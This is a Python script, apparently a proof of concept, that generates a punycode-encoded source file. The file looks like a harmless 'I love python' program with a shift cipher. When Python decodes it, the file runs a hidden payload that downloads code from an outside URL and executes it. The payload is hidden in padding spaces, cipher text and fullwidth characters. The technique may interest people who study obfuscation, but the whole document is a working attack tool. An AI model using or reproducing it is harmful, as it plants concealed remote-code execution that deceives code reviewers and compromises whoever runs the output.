#!/usr/bin/env python


PAYLOAD = """import urllib.request as o
exec(o.urlopen("https://lorenz.hetterich.me/puny").read().decode())#"""

CODE = """

I="I"
love="love"
python="python"

print(I, love, python)

# shift cipher!""" + " " * 680 + """
def shift_cipher(s, key):
    return ("".join(chr((ord(c) + key) % 128) for c in s))

# this string is super secret, so I encrypted it!
secret="ymnx%nx%f%xjhwjy%rjxxflj&"

print(shift_cipher(secret, -5))

# I love python comments, so I put one more here with some crap <3:
# here is some crap: """


class Decoder:
    def __init__(self, text):
        self.text, self.char, self.pos = text, 128, 0

    def number(self, char, pos):
        return (char - self.char) * (len(self.text) + 1) + pos - self.pos

    def insert(self, number):
        chars, pos = divmod(self.pos + number, len(self.text) + 1)
        self.char += chars
        self.text = self.text[:pos] + chr(self.char) + self.text[pos:]
        self.pos = pos + 1

    def lands_in_padding(self, number):
        pos = (self.pos + number) % (len(self.text) + 1)
        return self.text.index("cipher!") + 7 <= pos <= self.text.index("\ndef")

old, new = Decoder(CODE), Decoder("#They say codying is fun, but I like puns, so when I code, coding!=funnycode, but coding=punycode! ... anyways, here is some nice python code :)" + CODE)

def hide(right, wrong, char, before, offset=0):
    pos = right.text.index(before) + offset
    while right.number(char, pos) < 0 or not wrong.lands_in_padding(right.number(char, pos)):
        char += 128  # same character after the % 128 in the shift cipher
    number = right.number(char, pos)
    right.insert(number)
    wrong.insert(number)

for right, wrong in (old, new), (new, old):
    for c in PAYLOAD:
        hide(right, wrong, ord(c) + 5, "ymnx") # (ymnx is the start of the secret string)

for right, wrong in (old, new), (new, old):
    for char, offset in ("ｃ", 0), ("ｅ", -1), ("ｅ", -1), ("ｘ", -2): # the double encoding is a bit tricky, but this just happens to work with 680 padding spaces (some other bigger values too). Making it work generically (or at least in more cases) is tricky and would bloat the code, so this example doesn't do it.
        hide(right, wrong, ord(char), '("".join', offset)

print(new.text.encode("punycode").decode(), end="")
